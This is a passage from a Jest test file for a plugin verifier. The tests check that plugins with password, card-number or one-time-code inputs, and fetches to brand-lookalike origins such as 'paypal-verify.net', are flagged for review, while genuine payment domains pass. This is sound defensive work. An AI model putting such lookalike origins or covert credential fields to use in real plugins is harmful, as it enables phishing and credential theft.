  it('asks the reviewer about a password input built with createElement', () => {
    const { result, status, messages } = credentials(
      `const R = globalThis.__AGLYN_PLUGIN_HOST__.React;
       export function register() { return R.createElement('input', { type: 'password', name: 'pw' }) }\n`,
    )
    // A question, never a refusal: a real plugin may own a sign-in.
    expect(result.ok).toBe(true)
    expect(status).toBe('question')
    expect(messages).toEqual([expect.stringContaining('a password')])
  })

  it('reads a card or code autocomplete token, setAttribute and a constant', () => {
    const { messages } = credentials(
      `const CC = 'cc-number';
       export function register() {
         const el = document.createElement('input');
         el.setAttribute('autocomplete', 'one-time-code');
         return { autoComplete: CC };
       }\n`,
    )
    expect(messages).toEqual(
      expect.arrayContaining([
        expect.stringContaining('a card number'),
        expect.stringContaining('a one-time code'),
      ]),
    )
  })

  it('reads an input in an HTML string or template', () => {
    const { status } = credentials(
      'export function register(h) { h.el.innerHTML = `<form><input type="password" name="p"></form>` }\n',
    )
    expect(status).toBe('question')
  })

  it('passes ordinary inputs — an email, a search box, a promo code', () => {
    const { status, messages } = credentials(
      `const R = globalThis.__AGLYN_PLUGIN_HOST__.React;
       export function register() {
         return [
           R.createElement('input', { type: 'email', autoComplete: 'email' }),
           R.createElement('input', { type: 'search', placeholder: 'Password reset help' }),
           R.createElement('input', { name: 'promo', autoComplete: 'off' }),
         ]
       }\n`,
    )
    expect(status).toBe('pass')
    expect(messages).toEqual([])
  })

  it('re-verifies every stored verdict from the checker before this one', () => {
    expect(PLUGIN_VERIFIER_VERSION).toBeGreaterThanOrEqual(7)
  })
})

describe('declared origins that wear a brand (AGL-3365)', () => {
  const network = (declaredNetwork: string[]) => {
    const result = checkPluginBundle(
      `export function register() { return fetch('${declaredNetwork[0]}/v1') }\n`,
      { declaredNetwork },
    )
    return {
      result,
      status: result.checks.find((check) => check.id === 'network')?.status,
      messages: result.problems
        .filter((problem) => problem.check === 'network')
        .map((problem) => problem.message),
    }
  }

  it('asks the reviewer about a lookalike origin, the platform included', () => {
    for (const origin of ['https://paypal-verify.net', 'https://api.aglyn-billing.com']) {
      const { result, status, messages } = network([origin])
      // A question for the review every version gets, never a refusal.
      expect(result.ok).toBe(true)
      expect(status).toBe('question')
      expect(messages).toEqual([expect.stringContaining('is not')])
    }
  })

  it('passes a plugin that integrates with PayPal or Stripe on their own domains', () => {
    const { status, messages } = network([
      'https://api-m.paypal.com',
      'https://api.stripe.com',
      'https://app.aglyn.com',
    ])
    expect(status).toBe('pass')
    expect(messages).toEqual([])
  })

  it('re-verifies every stored verdict from the checker before this one', () => {
    expect(PLUGIN_VERIFIER_VERSION).toBeGreaterThanOrEqual(8)
  })
})
